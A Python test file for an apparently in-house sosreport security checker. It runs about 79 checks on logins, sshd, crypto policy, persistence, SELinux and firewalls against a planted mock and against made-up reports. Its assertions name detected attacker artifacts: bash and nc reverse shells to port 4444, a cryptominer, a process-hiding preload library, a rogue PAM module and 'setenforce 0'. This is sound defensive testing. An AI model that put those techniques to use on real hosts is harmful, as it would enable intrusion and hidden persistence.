#!/usr/bin/env python3
"""
The security checks of a sosreport (backend/parsers/sosreport/_seccheck.py and the pages sec_logins, sec_ssh,
sec_persistence, sec_jobs, sec_selinux, sec_firewall, sec_checks, security), on made-up reports and on the mock sosreport
(tests/fixtures/diagnostics-mock), through the real Flask blueprint:

 1. The catalogue: 79 checks (A11-A15, L11-L14 and the audit records of L6 are tested in sos_security_audit_bruteforce.test.py; P16, P17, A9, A10 and W1, W2 of Web Access Logs are tested in sos_security_artex.test.py; T1-T3, the TLS of web servers, are tested in sos_security_tls.test.py; S13, post-quantum readiness of sshd's key exchange, cites NIST IR 8547 4.1.2; S14, SHA-1 and DSA
    signatures, CIS 1.6.3 and NIST SP 800-131A Rev. 2), each with a severity, what it reads, the secure setting, a remediation, a page and
    its references - a CIS RHEL 9 Benchmark recommendation with its version, section and title, a STIG requirement
    with its id, a MITRE ATT&CK technique with its id and name (one check, A2, cites none); the source is
    "Jacarium"; the reference is in the row, the hover text, the detail and the Findings line. That services listen
    on every interface is no check (the old F3): Network > Connections says it. The suspicious cron job (the old P6)
    is J1 of Scheduled Jobs, for every place a job is scheduled.
 2. The planted mock: every check a file of the mock can trip is a violation with the names found; the quiet mock:
    nothing but the fact that services listen on every interface, and `rpm -Va` (not collected) is "not in this
    sosreport", never a pass.
 3. Missing input: a report that holds nothing leaves all 79 checks unjudged - never passed, no GOOD - and each
    names the files it looked for (its pages say so once, without a row per check); a report with one input judges
    only what that input answers and lists the rest as "Not in this sosreport".
 4. Logins: the journal stands in for var/log/secure; a rotated, compressed log is read before the live one; a
    success before the failures is not "after repeated failures"; a key-only server's closed pre-auth connections
    count; the counters are bounded.
 5. sshd: `sshd -T` wins over the files; in the files the first value wins, an included file is read where it is
    included, a Match block is not followed, an option that is not set takes OpenSSH's default; weak algorithm
    lists; "-name" removes a name. S8: the policy and its subpolicies - the packaged ones that weaken (SHA1,
    AD-SUPPORT-LEGACY, NO-ENFORCE-EMS, AD-SUPPORT by the release), the ones that restrict, one of the host's own by
    what its .pmod file does. S14: ssh-rsa and ssh-dss in the lists in force (sshd -T, sshd_config, the crypto
    policy's list - RHEL 8's command line wins), else what this OpenSSH accepts by default; a DSA host key; a list
    that cannot be told is not judged, never a pass.
 6. Persistence: a deleted executable outside the package directories and a memfd one (High), an update under /usr
    is not listed; an empty `rpm -Va` capture; a package list without a signature column is not judged. Miners: the
    names and the pool schemes P2 knows; P14, an outgoing connection to a public address on a mining pool's port
    (Medium only for a port little else uses held by a program from no package; never a listening socket, an
    incoming connection or a private peer; the documentation ranges count as public); P15, a program from no
    package at 80 % of a CPU or more with five minutes of CPU time (sos's map of programs to packages first, the
    path after; kernel threads, packaged programs, bursts and bare names are not listed); both name the file they
    miss instead of passing.
 7. SELinux and audit: disabled (High), permissive only in the configuration, no sestatus; sos's ausearch capture
    stands in for the denials only.
 8. Firewall: no firewall at all (F1, and F2 does not apply), an nftables input chain that accepts everything, an
    iptables policy DROP, a trusted zone.
 9. No secret: the planted password-looking value, a password hash in /etc/passwd and a URL's credentials are in no
    result, page, Findings line or /get_tab_data answer.
10. Cost: a page evaluates only its own checks; the log scans are shared between the pages and done again only when
    the file changes.
11. The pages through /load_tab: the shared kinds page (two-line templates), the Findings strip with what a
    sosreport cannot show, the group page's status cards; the tabs are registered with icons the sidebar maps.
12. Scheduled Jobs: a row per job of every source (the system crontab, cron.d, the periodic scripts, anacron, the
    users' crontabs, the cron log, at, the timers of /usr/lib, /etc, /etc/systemd/user and a transient one) with who
    it runs as, its schedule, the next and the last run, its program (never its command line) and the file it was
    read from; the checks J1-J10 on the planted mock and on made-up trees; each input that is not in the report is
    said with the file looked for, never a pass; the references as verified (CIS 2.4.1.8 and 2.4.2.1, ATT&CK
    T1053.002 / .003 / .006 - not the revoked T1053.001).

Needs the backend venv (Flask); run-all.sh picks it up as a .test.py. Every name and address is made up.
"""
import gzip
import json
import os
import re
import shutil
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.abspath(os.path.join(HERE, ".."))
BACKEND = os.path.join(REPO, "backend")
MOCK = os.path.join(HERE, "fixtures", "diagnostics-mock")
sys.path.insert(0, BACKEND)
sys.path.insert(0, MOCK)

from flask import Flask  # noqa: E402

import log_viewer as lv  # noqa: E402
import mock_sos_security  # noqa: E402
import mock_sosreport  # noqa: E402
from parsers.sosreport import _seccheck as sc  # noqa: E402
from parsers.sosreport import network_connections, sec_checks, sec_firewall, sec_jobs, sec_logins, sec_persistence, sec_selinux, sec_ssh, security  # noqa: E402

WORK = tempfile.mkdtemp(prefix="diag-sos-security-")
results = []
PAGES = ("sec_checks", "sec_logins", "sec_ssh", "sec_persistence", "sec_jobs", "sec_selinux", "sec_firewall", "sec_tls", "sec_web")
CHECK_PAGES = tuple(p for p in PAGES if p != "sec_jobs")     # the pages whose rows are checks; Scheduled Jobs lists jobs


def check(label, ok, detail=""):
    results.append((label, bool(ok)))
    print(("  ok    " if ok else "  FAIL  ") + label + (f": {str(detail)[:1200]}" if detail and not ok else ""))


def write(root, rel, body):
    p = os.path.join(root, rel)
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "w") as f:
        f.write(body)


def fresh(name, files=None):
    root = os.path.join(WORK, name)
    shutil.rmtree(root, ignore_errors=True)
    write(root, "version.txt", "sosreport: 4.7.0\n")
    for rel, body in (files or {}).items():
        write(root, rel, body)
    return root


def by_id(res):
    return {r["id"]: r for r in res}


def client():
    app = Flask(__name__, template_folder=os.path.join(BACKEND, "templates"))
    app.register_blueprint(lv.log_viewer)
    app.secret_key = "diagnostics-sos-security-test"
    return app.test_client()


def post(c, route, directory, tab, sub_tab=None):
    body = {"directory": directory, "report_type": "sosreport", "tab": tab}
    if sub_tab:
        body["sub_tab"] = sub_tab
    r = c.post(route, json=body)
    return r.status_code, (r.get_json() or {})


def names(res):
    return [i["name"] for i in res["items"]]


try:
    print("the catalogue")
    C = sc.CHECKS
    check("1. 79 checks, eight pages, ids by page (L, S, P, J, A, F, T, W); F3 is not one, and P6 (the suspicious cron job) is J1 now", len(C) == 79 and "F3" not in C and "P6" not in C and {c["area"] for c in C.values()} == set(sc.AREAS)
          and all(cid[0] == {"sec_logins": "L", "sec_ssh": "S", "sec_persistence": "P", "sec_jobs": "J", "sec_selinux": "A", "sec_firewall": "F", "sec_tls": "T", "sec_web": "W"}[c["area"]] for cid, c in C.items())
          and [cid for cid in C if cid[0] == "J"] == [f"J{n}" for n in range(1, 11)], len(C))
    check("1. every check has a severity, what it reads, the secure setting and a remediation; all but A2 (SELinux denials: nothing public to cite) and A14 (the rule keys: a review aid) name a reference; S13 (post-quantum readiness) is Low, not more",
          all(c["severity"] in sc.SEVERITIES and c["look"] and c["secure"] and c["fix"] for c in C.values()) and [cid for cid, c in C.items() if not c["refs"]] == ["A2", "A14"] and C["S13"]["severity"] == "Low" and C["S13"]["area"] == "sec_ssh")
    check("1. a reference is a CIS RHEL 9 Benchmark recommendation with its version, section and title, a MITRE ATT&CK technique with its id and name, a STIG requirement with its id, or a section of NIST IR 8547, NIST SP 800-131A Rev. 2 or NIST SP 800-52 Rev. 2 with its number and title, or an RFC with its number and title",
          all(re.match(r"^CIS RHEL 9 Benchmark v2\.0\.0 \d+(\.\d+)+ \(Ensure .+\)$", r) or re.match(r"^MITRE ATT&CK T\d{4}(\.\d{3})? \(.+\)$", r) or re.match(r"^DISA STIG RHEL 9 V2R10 RHEL-09-\d{6} \(RHEL 9 must .+\)$", r)
              or re.match(r"^NIST IR 8547 \d+(\.\d+)+ \(.+\)$", r) or re.match(r"^NIST SP 800-131A Rev\. 2 \d+ \(.+\)$", r) or re.match(r"^NIST SP 800-52 Rev\. 2 \d+(\.\d+)+ \(.+\)$", r) or re.match(r"^RFC \d{4} \(.+\)$", r) for c in C.values() for r in c["refs"]),
          [r for c in C.values() for r in c["refs"]][:6])
    allrefs = [r for c in C.values() for r in c["refs"]]
    check("1. the references as verified: PermitRootLogin is 5.1.20, the lockout 5.3.3.1.1, FIPS mode RHEL-09-671010, the hashes of system files RHEL-09-214030; ATT&CK's Impair Defenses sub-techniques by their current ids (T1685, T1685.004, T1686), none by a revoked one",
          "CIS RHEL 9 Benchmark v2.0.0 5.1.20 (Ensure sshd PermitRootLogin is disabled)" in C["S1"]["refs"] and "CIS RHEL 9 Benchmark v2.0.0 5.3.3.1.1 (Ensure password failed attempts lockout is configured)" in C["S11"]["refs"]
          and C["S9"]["refs"] == ["DISA STIG RHEL 9 V2R10 RHEL-09-671010 (RHEL 9 must enable FIPS mode.)"] and any("RHEL-09-214030" in r for r in C["P11"]["refs"])
          and "MITRE ATT&CK T1685 (Disable or Modify Tools)" in C["A1"]["refs"] and "MITRE ATT&CK T1685.004 (Disable or Modify Tools: Disable or Modify Linux Audit System Log)" in C["A3"]["refs"]
          and "MITRE ATT&CK T1686 (Disable or Modify System Firewall)" in C["F1"]["refs"] and not any("T1562" in r for r in allrefs), [r for r in allrefs if "T1562" in r])
    check("1. the short reference of the list's column", sc.reference_short("L2") == "T1110, T1078" and sc.reference_short("S1") == "CIS 5.1.20 · T1078.003" and sc.reference_short("S5") == "CIS 5.1.4, 5.1.5, 5.1.6" and sc.reference_short("S9") == "STIG RHEL-09-671010" and sc.reference_short("A2") == "-"
          and C["S13"]["refs"] == ["NIST IR 8547 4.1.2 (Key Establishment)"] and sc.reference_short("S13") == "NIST IR 8547 4.1.2")
    check("1. S14 (SHA-1 and DSA signatures, Low) cites CIS 1.6.3 and the two sections of NIST SP 800-131A Rev. 2; S8 (the weakened crypto policy, Medium) CIS 1.6.1 and 1.6.3",
          C["S14"]["refs"] == ["CIS RHEL 9 Benchmark v2.0.0 1.6.3 (Ensure system wide crypto policy disables sha1 hash and signature support)", "NIST SP 800-131A Rev. 2 3 (Digital Signatures)", "NIST SP 800-131A Rev. 2 9 (Hash Functions)"]
          and sc.reference_short("S14") == "CIS 1.6.3 \u00b7 NIST SP 800-131A Rev. 2 3, 9" and (C["S14"]["severity"], C["S14"]["area"], C["S14"]["title"]) == ("Low", "sec_ssh", "sshd accepts SHA-1 or DSA signatures")
          and sc.reference_short("S8") == "CIS 1.6.1, 1.6.3" and (C["S8"]["severity"], C["S8"]["title"]) == ("Medium", "System crypto policy is weakened") and "8.8" in C["S14"]["more"] and "10.0" in C["S14"]["more"]
          and "rsa-sha2-256" in C["S14"]["fix"], (C["S14"], sc.reference_short("S14"), sc.reference_short("S8")))

    print("the mock")
    planted, quiet = os.path.join(WORK, "planted"), os.path.join(WORK, "quiet")
    mock_sosreport.build(planted)
    mock_sosreport.build(quiet, quiet=True)
    P, Q = by_id(sec_checks.evaluate(planted)), by_id(sec_checks.evaluate(quiet))
    not_planted = {"P4", "F1"}     # a deleted executable and "no firewall at all" are planted on trees of their own below
    check("2. planted: every check is evaluated once, and every one the mock can trip is a violation", len(P) == 79 and {cid for cid, r in P.items() if r["verdict"] != "violation"} == not_planted and all(P[c]["verdict"] == "pass" for c in not_planted),
          {cid: r["verdict"] for cid, r in P.items() if r["verdict"] != "violation"})
    check("2. planted logins: the brute force by its address, the login that followed, root over SSH, the second UID 0 account, the service account with a shell",
          "203.0.113.99" in names(P["L1"]) and P["L1"]["items"][0]["what"] == "240 failed logins" and "svcuser from 203.0.113.99" in names(P["L2"]) and "after 240 failures" in P["L2"]["items"][0]["what"]
          and names(P["L3"]) == ["root from 203.0.113.99"] and names(P["L4"]) == ["toor"] and names(P["L5"]) == ["svcuser"], (names(P["L1"]), names(P["L2"]), names(P["L3"])))
    check("2. planted accounts: created accounts and the wheel membership (raised to High) and, from the audit log alone, the removed account; the sudo rules, the account without a password, the login from outside, the refused sudo",
          set(names(P["L6"])) == {"toor", "backup", "olduser"} and P["L6"]["severity"] == "High" and set(names(P["L7"])) == {"deploy", "svcuser"} and P["L7"]["severity"] == "High" and names(P["L8"]) == ["backup"]
          and names(P["L9"]) == ["user from 2001:db8:feed::99"] and names(P["L10"]) == ["apache", "apache", "apache"], (names(P["L6"]), names(P["L7"]), names(P["L9"]), names(P["L10"])))
    check("2. planted sshd (read from the files): the included file's PermitRootLogin yes wins, the weak algorithms by name (raised to Medium), protocol 1, the trust options",
          P["S1"]["items"][0]["where"] == "etc/ssh/sshd_config.d/01-permitrootlogin.conf" and P["S4"]["items"][0]["where"].endswith("50-redhat.conf")
          and set(names(P["S5"])) == {"aes128-cbc", "3des-cbc", "hmac-md5", "hmac-sha1", "diffie-hellman-group1-sha1"} and P["S5"]["severity"] == "Medium" and names(P["S6"]) == ["Protocol"]
          and set(names(P["S7"])) == {"IgnoreRhosts", "PermitUserEnvironment"}, (P["S1"]["items"], names(P["S5"]), names(P["S7"])))
    check("2. planted crypto policy (S8, Medium): LEGACY, the packaged SHA1 subpolicy and the host's own EXAMPLE-COMPAT, whose file says what it turns on",
          names(P["S8"]) == ["LEGACY", "SHA1", "EXAMPLE-COMPAT"] and P["S8"]["severity"] == "Medium" and [i["kind"] for i in P["S8"]["items"]] == ["Crypto policy", "Subpolicy", "Subpolicy"]
          and P["S8"]["items"][1]["what"].startswith("turns SHA-1 back on") and P["S8"]["items"][1]["where"] == "etc/crypto-policies/state/current"
          and P["S8"]["items"][2]["what"] == "a subpolicy of this host that turns on protocol@TLS: TLS1.1, min_rsa_size = 1024" and P["S8"]["items"][2]["where"] == "etc/crypto-policies/policies/modules/EXAMPLE-COMPAT.pmod"
          and P["S8"]["note"] == "the policy is LEGACY:SHA1:EXAMPLE-COMPAT" and Q["S8"]["verdict"] == "pass" and Q["S8"]["note"] == "the policy is FIPS", P["S8"])
    s14 = [(i["name"], i["what"].split(":")[0]) for i in P["S14"]["items"]]
    check("2. planted signatures (S14, Medium, read from the files): ssh-rsa and ssh-dss in HostKeyAlgorithms, ssh-rsa and its certificate in PubkeyAcceptedAlgorithms, ssh-rsa in CASignatureAlgorithms with a trusted CA, the DSA host key - not the Ed25519 one",
          s14 == [("ssh-rsa", "HostKeyAlgorithms"), ("ssh-dss", "HostKeyAlgorithms"), ("ssh-rsa", "PubkeyAcceptedAlgorithms"), ("ssh-rsa-cert-v01@openssh.com", "PubkeyAcceptedAlgorithms"), ("ssh-rsa", "CASignatureAlgorithms"),
                  ("/etc/ssh/ssh_host_dsa_key", "HostKey")] and P["S14"]["severity"] == "Medium" and all(i["where"] == "etc/ssh/sshd_config" for i in P["S14"]["items"])
          and P["S14"]["items"][4]["what"] == "CASignatureAlgorithms: RSA with SHA-1; TrustedUserCAKeys is set: a certificate signed this way is accepted" and P["S14"]["items"][5]["kind"] == "Host key"
          and Q["S14"]["verdict"] == "pass" and Q["S14"]["note"] == "no ssh-rsa and no ssh-dss in HostKeyAlgorithms, PubkeyAcceptedAlgorithms, CASignatureAlgorithms, no DSA host key; read from the effective configuration (sshd -T)", (P["S14"], Q["S14"]))
    check("2. planted authentication: FIPS off (Info), nullok, no lockout, pam_permit and a module from /var/tmp",
          P["S9"]["severity"] == "Info" and len(P["S10"]["items"]) == 4 and names(P["S11"]) == ["pam_faillock"] and len(P["S12"]["items"]) == 2
          and any("/var/tmp/.cache/pam_audit.so" in i["what"] for i in P["S12"]["items"]), (names(P["S8"]), P["S12"]["items"]))
    check("2. planted key exchange (S13, Low): the KexAlgorithms line of sshd_config names no post-quantum exchange, and the package list says what this OpenSSH could offer",
          names(P["S13"]) == ["KexAlgorithms"] and P["S13"]["severity"] == "Low" and P["S13"]["items"][0]["where"] == "etc/ssh/sshd_config"
          and P["S13"]["items"][0]["what"] == "no post-quantum key exchange in the list; OpenSSH 8.7 has sntrup761x25519-sha512@openssh.com but does not offer it by default", P["S13"])
    check("2. planted processes: the two programs in temporary directories, the miner, the reverse shells (the command line and the sockets), the fake kernel thread",
          set(names(P["P1"])) == {"/tmp/.cache/kdevtmpfsi", "/dev/shm/.s/agent.py"} and names(P["P2"])[0] == "kdevtmpfsi" and {"bash", "nc"} <= set(names(P["P3"])) and any("holds a TCP socket to 203.0.113.66:4444" in i["what"] for i in P["P3"]["items"])
          and names(P["P5"]) == ["[kworker/3:1H]"], (names(P["P1"]), names(P["P3"]), names(P["P5"])))
    p14 = " | ".join(i["what"] for i in P["P14"]["items"])
    check("2. planted miners' connections (P14, Medium): the program from /tmp and the one no package owns on a pool's own port, the latter on a shared port too, a packaged program on a pool's own port - "
          "not the private peer on 4444, the listener on 5555, the web client whose port is 3333, a packaged program on 9999",
          names(P["P14"]) == ["kdevtmpfsi", "example-cruncher", "example-cruncher", "example-worker"] and P["P14"]["severity"] == "Medium" and "203.0.113.140:14444, a port mining pools use (pid 8806); its program is not from a package" in p14
          and "203.0.113.141:5555, a port mining pools and ordinary software use" in p14 and "198.51.100.88:3333, a port mining pools use (pid 4312); its program is from a package (example-worker-2.3.1-4.el9.x86_64)" in p14
          and mock_sos_security.PRIVATE_PEER not in p14 and "203.0.113.76" not in p14 and ":9999" not in p14 and "203.0.113.66" not in p14
          and "2 to a port ordinary software uses too, from a program that is packaged or not known, 1 to a private address" in P["P14"]["note"]
          and P["P14"]["items"][1]["link"]["link"] == {"text": "example-cruncher", "tab": "network", "sub_tab": "network_connections", "query": "filters=remote=203.0.113.140", "title": "Network > Connections, the sockets with this peer"}, (P["P14"]["note"], p14))
    check("2. planted load (P15, Low): the two programs no package owns - one under /opt, where only sos's map says so - with ps's average and the CPU time; the packaged worker at 88 %, the four-second compiler and the bare name are counted, not listed",
          names(P["P15"]) == ["/srv/example/bin/example-cruncher", "/opt/example/bin/example-solver"] and P["P15"]["severity"] == "Low"
          and P["P15"]["items"][0]["what"] == "187 % of a CPU on average since it started, 93 h 30 min of CPU time; no package owns /srv/example/bin/example-cruncher (pid 8806, user svcuser)"
          and P["P15"]["items"][0]["link"]["link"]["sub_tab"] == "processes" and P["P15"]["items"][0]["link"]["link"]["query"] == "example-cruncher"
          and "not the load when sos ran; at that load and not listed: 1 from a package, 1 shown without a path (where it comes from is not known), 1 with less than 5 minutes of CPU time" in P["P15"]["note"], P["P15"])
    check("2. quiet: no connection to a pool port and no load from outside a package - both pass on data, the packaged worker at 88 % is said, not listed",
          Q["P14"]["verdict"] == "pass" and Q["P15"]["verdict"] == "pass" and "1 from a package" in Q["P15"]["note"], (Q["P14"], Q["P15"]))
    check("1. P14 and P15 are Jacarium's, cite ATT&CK T1496.001 (Compute Hijacking, the sub-technique of Resource Hijacking) and say in their own words what else meets them",
          C["P14"]["refs"] == C["P15"]["refs"] == ["MITRE ATT&CK T1496.001 (Resource Hijacking: Compute Hijacking)"] and sc.reference_short("P14") == "T1496.001" and (C["P14"]["severity"], C["P15"]["severity"]) == ("Medium", "Low")
          and "Builds, databases, JVMs" in C["P15"]["fix"] and "an average over its life" in C["P15"]["more"] and "A port is a hint, not proof" in C["P14"]["fix"]
          and sc.id_hint("P15") == "P15 \u00b7 Jacarium check: Program from no package with high CPU usage (MITRE ATT&CK T1496.001 (Resource Hijacking: Compute Hijacking))", (C["P14"], C["P15"]))
    check("2. planted persistence: the units (the service a planted timer starts among them), the preload, rc.local (raised to High), the taint flags with the unsigned module, the modified programs, the unsigned package, ASLR",
          "P6" not in P and set(names(P["P7"])) == {"netns-cleanup.service", "dbus-helper.service", "cache-refresh.service"}
          and set(names(P["P8"])) == {"/usr/local/lib/libprocesshider.so"} and P["P9"]["severity"] == "High" and "example_fastpath" in names(P["P10"])
          and set(names(P["P11"])) == {"/usr/bin/ps", "/usr/sbin/sshd", "/usr/lib64/security/pam_unix.so"} and names(P["P12"]) == ["example-fastpath-kmod-0.9.3-1.el9.x86_64"] and names(P["P13"]) == ["kernel.randomize_va_space"],
          (names(P["P7"]), names(P["P10"]), names(P["P11"])))
    check("2. planted SELinux and audit: permissive (Medium), the denials by domain, auditing off, no rules, the anomaly records, the failed authentications, auditing switched off, setenforce 0",
          P["A1"]["severity"] == "Medium" and names(P["A2"]) == ["httpd_t"] and P["A2"]["total"] == 10 and names(P["A3"]) == ["enabled 0"] and len(P["A4"]["items"]) == 1
          and {"ANOM_ABEND", "ANOM_PROMISCUOUS"} == set(names(P["A5"])) and P["A5"]["severity"] == "Medium" and names(P["A6"]) == ["svcuser"] and len(P["A7"]["items"]) == 2 and names(P["A8"]) == ["setenforce 0"],
          (P["A1"], names(P["A3"]), names(P["A5"])))
    check("2. planted firewall: the trusted zone, the listeners on every interface, the insecure ones, the kernel settings, the promiscuous interface",
          names(P["F2"]) == ["trusted"] and "F3" not in P and {"in.telnetd 23/tcp", "in.tftpd 69/udp", "redis-server 6379/tcp"} == set(names(P["F4"])) and len(P["F5"]["items"]) == 2 and names(P["F6"]) == ["eth1"],
          (names(P["F2"]), names(P["F4"]), names(P["F6"])))
    check("2. quiet: no violation; rpm -Va was not collected: the two checks that read it are not in this sosreport, never a pass; at is not installed: its two checks do not apply; the rest passes",
          {cid: r["verdict"] for cid, r in Q.items() if r["verdict"] != "pass"} == {"P11": "missing", "J9": "missing", "J4": "na", "J6": "na"} and "rpm.rpmva" in Q["P11"]["reason"] and "rpm.rpmva" in Q["J9"]["reason"]
          and Q["S1"]["note"].endswith("the effective configuration (sshd -T)")
          and Q["S13"]["note"] == "KexAlgorithms offers sntrup761x25519-sha512@openssh.com; read from the effective configuration (sshd -T)", {cid: r["verdict"] for cid, r in Q.items() if r["verdict"] != "pass"})
    fq = sec_checks.findings(quiet)
    check("2. quiet findings: no BAD and no WARN; the missing rpm -Va is said with the files looked for; what a sosreport cannot show closes the strip's info lines",
          not any(f["severity"] in ("bad", "warn") for f in fq) and any(f["title"].startswith("No `rpm -Va` output in this sosreport: P11, J9 not judged") and "sos_commands/rpm/rpm_-Va" in f["detail"] for f in fq)
          and any(f["title"].startswith("A sosreport cannot show: memory contents") for f in fq), [f["title"] for f in fq])

    print("missing input")
    empty = fresh("empty")
    E = by_id(sec_checks.evaluate(empty))
    check("3. a report that holds nothing: all 79 checks are not judged - none passes - and each names where it looked", len(E) == 79 and all(r["verdict"] == "missing" and r["looked"] and r["what"] for r in E.values()),
          {cid: r["verdict"] for cid, r in E.items() if r["verdict"] != "missing"})
    fe = sec_checks.findings(empty)
    g = security.parse(empty)
    check("3. its Findings hold no GOOD; the group page counts 79 not judged, 0 passed, and every page's badge is NO DATA",
          not any(f["severity"] == "good" for f in fe) and g["checks"]["missing"] == 79 and g["checks"]["pass"] == 0 and [a["badge"] for a in g["areas"]] == ["muted"] * 8 and not any(f["severity"] == "good" for f in g["findings"]), g["checks"])
    check("3. nothing judged is said once, with every file looked for - on the page of all checks, on a page of its own checks and on the group page - and the pages list no row",
          [f["title"] for f in fe][0] == "Nothing the 79 security checks read is in this sosreport: none judged" and len(fe) == 2
          and all(p in fe[0]["detail"] for p in ("var/log/secure", "sos_commands/ssh/sshd_-T", "sos_commands/rpm/rpm_-Va", "sos_commands/networking/ss_-peaonmi", "etc/crontab", "sos_commands/atd/atq", "sos_commands/systemd/systemctl_list-timers_--all"))
          and [f["title"] for f in sec_ssh.findings(empty)][0] == "Nothing the 14 security checks read is in this sosreport: none judged" and "" not in sec_checks.parse(empty) and "" not in sec_ssh.parse(empty)
          and [f["title"] for f in g["findings"]] == ["Nothing the 79 security checks read is in this sosreport: none judged", "Tracked Issues: 2 issues can't be told from this report", sc.LIMITS[0]], [f["title"] for f in g["findings"]])
    one = fresh("one", {"etc/passwd": "root:x:0:0::/root:/bin/bash\nbin:x:1:1::/bin:/sbin/nologin\n"})
    obj = sec_checks.parse(one)[""]["S1"]
    check("3. a check that was not judged: the muted badge 'Not in this sosreport', the hover text and the detail name the files",
          obj["_state"]["kind"] == "muted" and obj["_state"]["text"] == "Not in this sosreport" and "etc/ssh/sshd_config" in obj["_state"]["why"] and obj["_detail"]["findings"][0]["title"] == "No sshd configuration in this sosreport"
          and "sos_commands/ssh/sshd_-T" in obj["_detail"]["findings"][0]["detail"], obj["_state"])
    O = by_id(sec_logins.evaluate(one))
    check("3. a report with etc/passwd alone judges the three checks it answers and nothing else",
          {cid for cid, r in O.items() if r["verdict"] == "pass"} == {"L4", "L5", "L8"} and all(r["verdict"] == "missing" for cid, r in O.items() if cid not in ("L4", "L5", "L8")), {cid: r["verdict"] for cid, r in O.items()})

    print("logins")
    fail = lambda n, addr, t="01": "".join(f"Oct 11 {t}:00:{i % 60:02d} web sshd[{100 + i}]: Failed password for root from {addr} port {5000 + i} ssh2\n" for i in range(n))   # noqa: E731
    ok_line = lambda addr, t, user="root": f"Oct 11 {t}:30:00 web sshd[999]: Accepted password for {user} from {addr} port 6000 ssh2\n"   # noqa: E731
    j = fresh("journal", {"sos_commands/logs/journalctl_--no-pager": "Oct 11 00:00:01 web systemd[1]: Started something.\n" + fail(25, "198.51.100.5") + ok_line("198.51.100.5", "02")})
    J = by_id(sec_logins.evaluate(j))
    check("4. without var/log/secure the journal is read: the brute force and the login that followed", names(J["L1"]) == ["198.51.100.5"] and names(J["L2"]) == ["root from 198.51.100.5"] and "journalctl_--no-pager" in J["L1"]["items"][0]["where"], J["L1"])
    before = fresh("before", {"var/log/secure": ok_line("198.51.100.5", "00") + fail(25, "198.51.100.5")})
    B = by_id(sec_logins.evaluate(before))
    check("4. a login BEFORE the failures is not a login after repeated failures", B["L1"]["verdict"] == "violation" and B["L2"]["verdict"] == "pass", B["L2"])
    rot = fresh("rotated", {"var/log/secure": ok_line("198.51.100.6", "09")})
    with gzip.open(os.path.join(rot, "var/log/secure-20261005.gz"), "wt") as fh:
        fh.write(fail(30, "198.51.100.6"))
    R = by_id(sec_logins.evaluate(rot))
    check("4. a rotated, compressed log is read, and before the live one: the failures of last week precede today's login", names(R["L1"]) == ["198.51.100.6"] and names(R["L2"]) == ["root from 198.51.100.6"], (R["L1"]["verdict"], R["L2"]["verdict"]))
    keyonly = fresh("keyonly", {"var/log/secure": "".join(f"Oct 11 01:00:{i:02d} web sshd[{i}]: Connection closed by authenticating user root 198.51.100.7 port {i} [preauth]\n" for i in range(30))})
    check("4. a key-only server logs no 'Failed': the closed pre-auth connections of one address count", names(by_id(sec_logins.evaluate(keyonly))["L1"]) == ["198.51.100.7"])
    saved = sec_logins.TRACK_MAX
    sec_logins.TRACK_MAX = 10
    try:
        many = fresh("many", {"var/log/secure": "".join(fail(1, f"198.51.100.{i}") for i in range(60)) + fail(40, "203.0.113.5")})
        M = by_id(sec_logins.evaluate(many))
        scan = sec_logins.auth_scan(sc.Report(many))
    finally:
        sec_logins.TRACK_MAX = saved
    check("4. the counters are bounded: past the limit the rest is counted together, never named as one address", len(scan["failed"]) == 11 and scan["failed"][sec_logins.OTHERS] == 90 and M["L1"]["verdict"] == "pass", (len(scan["failed"]), M["L1"]))
    nets = fresh("nets", {"var/log/secure": ok_line("192.0.2.77", "03", "user") + ok_line("198.51.100.200", "04", "user"), "sos_commands/networking/ip_-d_address": "2: eth0: <UP> mtu 1500\n    inet 192.0.2.10/24 brd 192.0.2.255 scope global eth0\n"})
    N = by_id(sec_logins.evaluate(nets))
    check("4. a login from a directly connected network is not listed, one from another network is", names(N["L9"]) == ["user from 198.51.100.200"], N["L9"])
    sud = fresh("sudo", {"etc/sudoers": "root ALL=(ALL) ALL\n%wheel ALL=(ALL) ALL\n# deploy ALL=(ALL) NOPASSWD: ALL\nops ALL=(root) NOPASSWD: /usr/bin/systemctl restart httpd\nALL ALL=(ALL) NOPASSWD:ALL\n"})
    S = by_id(sec_logins.evaluate(sud))["L7"]
    check("4. sudoers: a comment and a rule that names its command are not listed; NOPASSWD: ALL for everyone is High", names(S) == ["ALL"] and S["severity"] == "High", S)

    print("sshd")
    t_and_file = fresh("sshdt", {"sos_commands/ssh/sshd_-T": "port 22\npermitrootlogin yes\npasswordauthentication no\npermitemptypasswords no\nx11forwarding no\nciphers aes256-ctr,aes128-cbc\nmacs hmac-sha2-256\nkexalgorithms curve25519-sha256\n",
                                 "etc/ssh/sshd_config": "PermitRootLogin no\n"})
    T = by_id(sec_ssh.evaluate(t_and_file))
    check("5. sshd -T is the effective configuration: it wins over the file; a CBC cipher alone stays Low", T["S1"]["verdict"] == "violation" and T["S1"]["items"][0]["where"] == "sos_commands/ssh/sshd_-T" and T["S3"]["verdict"] == "pass"
          and names(T["S5"]) == ["aes128-cbc"] and T["S5"]["severity"] == "Low", (T["S1"], T["S5"]))
    files = fresh("sshdfiles", {"etc/ssh/sshd_config": "PermitRootLogin no\nInclude /etc/ssh/sshd_config.d/*.conf\nX11Forwarding=no\nCiphers -aes128-cbc,-3des-cbc\n\nMatch User backup\n    PermitRootLogin yes\n    PermitEmptyPasswords yes\n",
                                "etc/ssh/sshd_config.d/10-late.conf": "PermitRootLogin yes\nPasswordAuthentication no\nX11Forwarding yes\n"})
    F = by_id(sec_ssh.evaluate(files))
    check("5. in the files the first value wins (the main file before a later Include), Option=value is read, a Match block is not followed, a removed algorithm is not weak",
          F["S1"]["verdict"] == "pass" and F["S2"]["verdict"] == "pass" and F["S3"]["verdict"] == "pass" and F["S4"]["verdict"] == "violation" and F["S5"]["verdict"] == "pass" and "KexAlgorithms not set" in F["S5"]["note"],
          {k: (v["verdict"], v["note"]) for k, v in F.items() if k in ("S1", "S2", "S3", "S4", "S5")})
    bare = fresh("sshdbare", {"etc/ssh/sshd_config": "# all defaults\nUsePAM yes\n"})
    D = by_id(sec_ssh.evaluate(bare))
    check("5. an option that is not set takes OpenSSH's default, and the note says so: passwords are accepted (S3), root with a key only is not S1",
          D["S1"]["verdict"] == "pass" and "prohibit-password (not set: the default)" in D["S1"]["note"] and D["S3"]["verdict"] == "violation" and D["S6"]["verdict"] == "pass", (D["S1"]["note"], D["S3"]["verdict"]))
    check("5. the other inputs of the page are not in that report: not judged", all(D[c]["verdict"] == "missing" for c in ("S8", "S9", "S10", "S11", "S12")))

    # S13, post-quantum readiness: the list in force, else what this OpenSSH offers by default; never a guess
